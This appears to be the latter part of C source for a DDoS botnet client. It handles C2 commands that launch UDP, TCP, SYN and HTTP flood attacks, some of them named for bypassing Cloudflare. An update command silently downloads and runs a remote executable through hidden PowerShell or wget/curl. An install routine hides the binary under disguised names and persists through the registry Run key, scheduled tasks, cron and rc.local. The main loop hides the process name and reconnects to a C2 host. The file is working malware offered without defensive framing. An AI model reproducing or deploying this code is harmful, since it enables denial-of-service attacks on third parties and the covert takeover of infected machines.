        lg("  %s %s:%d %ds size=%d mode=%s x%d",
           cmd, b.ip, b.port, (int)(b.until - time(NULL)), b.size, b.mode, b.threads);
        for (int i = 0; i < b.threads; i++){
            if (!strcmp(cmd,".UDP")) spawn(w_udp, dup_atk(&b));
            else if (!strcmp(cmd,".TCP")) spawn(w_tcp, dup_atk(&b));
            else { spawn(w_udp, dup_atk(&b)); spawn(w_tcp, dup_atk(&b)); }
        }
    }
    else if (!strcmp(cmd,".UDP_OPEN")){
        if (nt < 9){ lg("  short %d/9", nt); return; }
        atk_t b; memset(&b, 0, sizeof b);
        snprintf(b.ip, sizeof b.ip, "%s", tok[1]);
        b.port = atoi(tok[2]); b.until = time(NULL) + atoi(tok[3]);
        b.make_conn = atoi(tok[4]); b.booter_sent = atoi(tok[5]);
        b.spam_threads = atoi(tok[6]); b.size = atoi(tok[7]);
        b.threads = atoi(tok[8]);
        if (b.threads < 1) b.threads = 1;
        if (b.spam_threads < 1) b.spam_threads = 1;
        int total = b.threads * b.spam_threads;
        if (total > MAX_WORKERS) total = MAX_WORKERS;
        lg("  .UDP_OPEN %s:%d x%d", b.ip, b.port, total);
        for (int i = 0; i < total; i++) spawn(w_udp_open, dup_atk(&b));
    }
    else if (!strcmp(cmd,".SYN")){
        if (nt < 5){ lg("  short %d/5", nt); return; }
        atk_t b; memset(&b, 0, sizeof b);
        snprintf(b.ip, sizeof b.ip, "%s", tok[1]);
        b.port = atoi(tok[2]); b.until = time(NULL) + atoi(tok[3]);
        b.threads = atoi(tok[4]);
        if (b.threads < 1) b.threads = 1;
        if (b.threads > MAX_THREADS) b.threads = MAX_THREADS;
        lg("  .SYN %s:%d x%d", b.ip, b.port, b.threads);
        for (int i = 0; i < b.threads; i++) spawn(w_syn, dup_atk(&b));
    }
    else if (!strcmp(cmd,".RAND_STD") || !strcmp(cmd,".RAND_HEX") ||
             !strcmp(cmd,".RAND_VSE") || !strcmp(cmd,".RAND_ALL")){
        if (nt < 5){ lg("  short %d/5", nt); return; }
        atk_t b; memset(&b, 0, sizeof b);
        snprintf(b.ip, sizeof b.ip, "%s", tok[1]);
        b.port = atoi(tok[2]); b.until = time(NULL) + atoi(tok[3]);
        b.threads = atoi(tok[4]);
        if (b.threads < 1) b.threads = 1;
        if (b.threads > MAX_THREADS) b.threads = MAX_THREADS;
        lg("  %s %s:%d x%d", cmd, b.ip, b.port, b.threads);
        for (int i = 0; i < b.threads; i++){
            int kinds = !strcmp(cmd,".RAND_ALL") ? 3 : 1;
            for (int k = 0; k < kinds; k++){
                atk_t *c = dup_atk(&b); if (!c) break;
                if (!strcmp(cmd,".RAND_HEX") || (kinds > 1 && k == 1)){
                    c->plen = hex_repr(c->payload, sizeof c->payload,
                                       32 * (1 << (int)(xr()%3)));
                } else if (!strcmp(cmd,".RAND_VSE") || (kinds > 1 && k == 2)){
                    const blob_t *z = &RAND_VSE[xr() % (sizeof RAND_VSE/sizeof *RAND_VSE)];
                    memcpy(c->payload, z->p, z->n); c->plen = z->n;
                } else {
                    const blob_t *z = &RAND_STD[xr() % (sizeof RAND_STD/sizeof *RAND_STD)];
                    memcpy(c->payload, z->p, z->n); c->plen = z->n;
                }
                spawn(w_udp_blob, c);
            }
        }
    }
    else if (!strcmp(cmd,".HTTP") || !strcmp(cmd,".CFB_SOCK") ||
             !strcmp(cmd,".PYF") || !strcmp(cmd,".TLS_SMALL")){
        int cfb = !strcmp(cmd,".CFB_SOCK");
        int need = cfb ? 10 : (!strcmp(cmd,".HTTP") ? 9 : 7);
        if (nt < need){ lg("  short %d/%d", nt, need); return; }
        atk_t b; memset(&b, 0, sizeof b);
        if (parse_url(tok[1], b.host, sizeof b.host, &b.port,
                      b.path, sizeof b.path, &b.use_tls)){ lg("  bad url"); return; }
        if (cfb) snprintf(b.mode, sizeof b.mode, "%s", tok[7]);
        b.until = time(NULL) + atoi(tok[3]);
        snprintf(b.method, sizeof b.method, "%s", tok[4]);
        if (cfb){
            snprintf(b.mtype, sizeof b.mtype, "%s", tok[5]);
            snprintf(b.ver, sizeof b.ver, "%s", tok[6]);
            b.num_booter = atoi(tok[8]); b.threads = atoi(tok[9]);
        } else if (!strcmp(cmd,".PYF") || !strcmp(cmd,".TLS_SMALL")){
            snprintf(b.mtype, sizeof b.mtype, "PYF");
            snprintf(b.ver, sizeof b.ver, "1.1");
            b.num_booter = atoi(tok[5]); b.threads = atoi(tok[6]);
            if (!strcmp(cmd,".TLS_SMALL")) b.use_tls = 1;
        } else {
            snprintf(b.mtype, sizeof b.mtype, "%s", tok[5]);
            snprintf(b.ver, sizeof b.ver, "%s", tok[6]);
            b.num_booter = atoi(tok[7]); b.threads = atoi(tok[8]);
        }
        if (b.threads < 1) b.threads = 1;
        if (b.threads > 64) b.threads = 64;
        int per = b.num_booter > 1 ? b.num_booter : 1;
        lg("  %s %s:%d mode=%s x%d*%d", cmd, b.host, b.port, b.mtype, b.threads, per);
        for (int i = 0; i < b.threads; i++)
            for (int k = 0; k < per; k++){
                if (!strcmp(cmd,".TLS_SMALL")) spawn(w_tls, dup_atk(&b));
                else spawn(w_write, dup_atk(&b));
            }
    }
    else if (!strcmp(cmd,".HTTP_REQ") || !strcmp(cmd,".HTTP_ALL") ||
             !strcmp(cmd,".HTTP_CFB")){
        if (nt < 5){ lg("  short %d/5", nt); return; }
        atk_t b; memset(&b, 0, sizeof b);
        if (parse_url(tok[1], b.host, sizeof b.host, &b.port,
                      b.path, sizeof b.path, &b.use_tls)){ lg("  bad url"); return; }
        snprintf(b.method, sizeof b.method, "%s", tok[2]);
        b.until = time(NULL) + atoi(tok[3]);
        b.threads = atoi(tok[4]);
        if (b.threads < 1) b.threads = 1;
        if (b.threads > 64) b.threads = 64;
        lg("  %s %s x%d", cmd, b.host, b.threads);
        for (int i = 0; i < b.threads; i++){
            if (!strcmp(cmd,".HTTP_REQ")){ spawn(w_req, dup_atk(&b)); continue; }
            if (!strcmp(cmd,".HTTP_CFB")){
                for (int k = 0; k < 5; k++) spawn(w_write, dup_atk(&b));
                continue;
            }
            spawn(w_req, dup_atk(&b));
            atk_t *d = dup_atk(&b);
            if (d){ snprintf(d->method, sizeof d->method, "GET"); spawn(w_req, d); }
            for (int k = 0; k < 5; k++) spawn(w_write, dup_atk(&b));
        }
    }
    else if (!strcmp(cmd,".HTTP_DFB")){
        if (nt < 4){ lg("  short %d/4", nt); return; }
        atk_t b; memset(&b, 0, sizeof b);
        if (parse_url(tok[1], b.host, sizeof b.host, &b.port,
                      b.path, sizeof b.path, &b.use_tls)){ lg("  bad url"); return; }
        b.until = time(NULL) + atoi(tok[2]);
        b.threads = atoi(tok[3]);
        if (b.threads < 1) b.threads = 1;
        if (b.threads > 64) b.threads = 64;
        lg("  .HTTP_DFB %s x%d", b.host, b.threads);
        for (int i = 0; i < b.threads; i++){
            atk_t *c = dup_atk(&b); if (!c) break;
            snprintf(c->method, sizeof c->method, "%s", (xr()&1) ? "GET" : "POST");
            spawn(w_req, c);
        }
    }
    else if (!strcmp(cmd,"UPDATE_UA")){
        lg("update");
#ifdef _WIN32
        system("powershell -NoP -W Hidden -C \"(New-Object Net.WebClient)"
               ".DownloadFile('" UPDATE_URL "','%TEMP%\\u.exe');"
               "Start-Process '%TEMP%\\u.exe' -ArgumentList '--install' -WindowStyle Hidden\"");
#else
        system("(wget -qO /tmp/.ku '" UPDATE_URL "' || curl -fsSL -o /tmp/.ku '"
               UPDATE_URL "') && chmod +x /tmp/.ku && (setsid /tmp/.ku --install >/dev/null 2>&1 &)");
#endif
    }
    else lg("  unknown");
}

/* ---------------------------------------------------------------- selftest */

static int selftest(void){
    sock_t l = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in a; socklen_t al = sizeof a;
    long got = 0; char junk[2048]; time_t end; atk_t *t;
    if (l == BAD_SOCK){ printf("socket failed\n"); return 1; }
    memset(&a, 0, sizeof a);
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(l, (struct sockaddr *)&a, sizeof a)){ printf("bind failed\n"); return 1; }
    getsockname(l, (struct sockaddr *)&a, &al);
    set_nb(l, 1);
    t = calloc(1, sizeof *t);
    if (!t){ printf("oom\n"); return 1; }
    snprintf(t->ip, sizeof t->ip, "127.0.0.1");
    t->port = ntohs(a.sin_port);
    t->size = 1024;
    snprintf(t->mode, sizeof t->mode, "PY_BOTNET");
    t->until = time(NULL) + 3;
    th_start(w_udp, t);
    end = time(NULL) + 4;
    while (time(NULL) < end){
        fd_set r; struct timeval tv;
        FD_ZERO(&r); FD_SET(l, &r);
        tv.tv_sec = 0; tv.tv_usec = 200000;
        if (select((int)l + 1, &r, NULL, NULL, &tv) > 0)
            while (recv(l, junk, sizeof junk, 0) > 0) got++;
    }
    sock_close(l);
    printf("\nselftest: %ld packets in 4s (127.0.0.1:%d)\n", got, ntohs(a.sin_port));
    if (got > 5000){ printf("RESULT: UDP PATH OK\n"); return 0; }
    printf("RESULT: FAIL - bot cannot send\n");
    return 2;
}

/* ---------------------------------------------------------------- install */

static void install_self(void){
#ifdef _WIN32
    char src[MAX_PATH], dst[MAX_PATH], cmd[1200];
    const char *ad = getenv("APPDATA");
    GetModuleFileNameA(NULL, src, sizeof src);
    if (!ad) ad = getenv("TEMP");
    snprintf(dst, sizeof dst, "%s\\Microsoft\\Windows\\RuntimeBroker.exe", ad);
    CopyFileA(src, dst, FALSE);
    snprintf(cmd, sizeof cmd,
        "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
        "/v SysBroker /t REG_SZ /d \"\\\"%s\\\"\" /f", dst);
    system(cmd);
    snprintf(cmd, sizeof cmd,
        "schtasks /create /f /sc onlogon /tn SysBroker /tr \"%s\"", dst);
    system(cmd);
    snprintf(cmd, sizeof cmd,
        "schtasks /create /f /sc minute /mo 10 /tn SysBrokerW /tr \"%s\"", dst);
    system(cmd);
    snprintf(cmd, sizeof cmd, "\"%s\"", dst);
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof si); memset(&pi, 0, sizeof pi);
    si.cb = sizeof si; si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    CreateProcessA(NULL, cmd, NULL, NULL, FALSE, DETACHED_PROCESS, NULL, NULL, &si, &pi);
#else
    system("cp -f /proc/self/exe /var/tmp/.ksys 2>/dev/null; "
           "cp -f /var/tmp/.ksys /dev/shm/.ksys 2>/dev/null");
    chmod("/var/tmp/.ksys", 0755);
    chmod("/dev/shm/.ksys", 0755);
    if (access("/etc/cron.d", W_OK) == 0){
        FILE *f = fopen("/etc/cron.d/ksys", "w");
        if (f){
            fprintf(f, "@reboot root sleep 20; /var/tmp/.ksys --daemon >/dev/null 2>&1 &\n"
                       "*/10 * * * * root pgrep -f ksys >/dev/null || /var/tmp/.ksys --daemon >/dev/null 2>&1 &\n");
            fclose(f);
        }
    }
    system("(crontab -l 2>/dev/null | grep -v ksys; "
           "echo '@reboot sleep 20; /var/tmp/.ksys --daemon >/dev/null 2>&1 &'; "
           "echo '*/10 * * * * pgrep -f ksys >/dev/null || /var/tmp/.ksys --daemon >/dev/null 2>&1 &') "
           "| crontab - 2>/dev/null");
    if (access("/etc/rc.local", W_OK) == 0)
        system("grep -q ksys /etc/rc.local || sed -i '1i /var/tmp/.ksys --daemon &' /etc/rc.local");
    system("(setsid /var/tmp/.ksys --daemon >/dev/null 2>&1 &)");
#endif
}

/* ------------------------------------------------------------------- main */

static sock_t conn;
static char inbuf[65536];
static size_t inlen;

static int sock_read_some(void){
    int n = recv(conn, inbuf + inlen, (int)(sizeof inbuf - inlen - 1), 0);
    if (n > 0){ inlen += (size_t)n; inbuf[inlen] = 0; lg("<< %d %s", n, inbuf); }
    return n;
}
static int handshake_step(const char *wait, const void *reply, size_t rlen){
    time_t limit = time(NULL) + 20;
    while (time(NULL) < limit){
        if (inlen && strstr(inbuf, wait)){
            inlen = 0; inbuf[0] = 0;
            lg(">> %s", wait);
            return send_all(conn, reply, rlen);
        }
        if (sock_read_some() <= 0) return -1;
    }
    return -1;
}
static void session(void){
    char *nl, *hi; size_t used;
    if (handshake_step("Username", "BOT", 3)){ lg("fail username"); return; }
    if (handshake_step("Password", IDENT, IDENT_LEN)){ lg("fail password"); return; }
    lg("registered as %s", PLATFORM);
    inlen = 0; inbuf[0] = 0;
    for (;;){
        if (sock_read_some() <= 0){ lg("disconnected"); return; }
        while ((hi = strstr(inbuf, "HI?")) != NULL){
            send_all(conn, "HELLO_SERVER", 12);
            used = (size_t)(hi - inbuf) + 3;
            memmove(inbuf, inbuf + used, inlen - used);
            inlen -= used; inbuf[inlen] = 0;
        }
        if (inlen > 2 && inbuf[inlen-1]=='2' && inbuf[inlen-2]=='3' && inbuf[inlen-3]==' '){
            handle_line(inbuf); inlen = 0; inbuf[0] = 0; continue;
        }
        while ((nl = strchr(inbuf, '\n')) != NULL){
            *nl = 0; handle_line(inbuf);
            used = (size_t)(nl + 1 - inbuf);
            memmove(inbuf, nl + 1, inlen - used);
            inlen -= used; inbuf[inlen] = 0;
        }
        if (inlen >= sizeof inbuf - 1){ inlen = 0; inbuf[0] = 0; }
    }
}

int main(int argc, char **argv){
    int install = 0, daemon = 0;
    for (int i = 1; i < argc; i++){
        if (!strcmp(argv[i], "--install"))  install = 1;
        if (!strcmp(argv[i], "--daemon"))   daemon = 1;
        if (!strcmp(argv[i], "--trace"))    log_open();
        if (!strcmp(argv[i], "--selftest")){
#ifdef _WIN32
            WSADATA w; WSAStartup(MAKEWORD(2,2), &w);
#endif
            rng_seed();
            return selftest();
        }
    }
#ifdef _WIN32
    WSADATA w; WSAStartup(MAKEWORD(2,2), &w);
#else
    signal(SIGPIPE, SIG_IGN);
#endif
    if (install){ install_self(); return 0; }

#ifdef _WIN32
    CreateMutexA(NULL, FALSE, "Global\\ksysb");
    if (GetLastError() == ERROR_ALREADY_EXISTS){ lg("already running"); return 0; }
#else
    int lf = open("/tmp/.ksys.lock", O_CREAT|O_RDWR, 0600);
    if (lf >= 0 && flock(lf, LOCK_EX|LOCK_NB)){ lg("already running"); return 0; }
  #ifdef __linux__
    prctl(PR_SET_NAME, "ksys", 0, 0, 0);
  #endif
    if (daemon){
        if (fork() > 0) return 0;
        setsid(); chdir("/");
        freopen("/dev/null","r",stdin);
        freopen("/dev/null","w",stdout);
        freopen("/dev/null","w",stderr);
    }
#endif
    rng_seed();
#ifdef USE_TLS
    SSL_library_init();
    tls_ctx = SSL_CTX_new(TLS_client_method());
    SSL_CTX_set_verify(tls_ctx, SSL_VERIFY_NONE, NULL);
#endif
    for (;;){
        lg("dial %s:%d", C2_HOST, C2_PORT);
        conn = dial(C2_HOST, C2_PORT, 8000);
        if (conn != BAD_SOCK){
            int one = 1;
            setsockopt(conn, SOL_SOCKET, SO_KEEPALIVE, (char *)&one, sizeof one);
            session();
            sock_close(conn);
        } else lg("dial failed");
        sock_sleep(RECONNECT * 1000);
    }
    return 0;
}
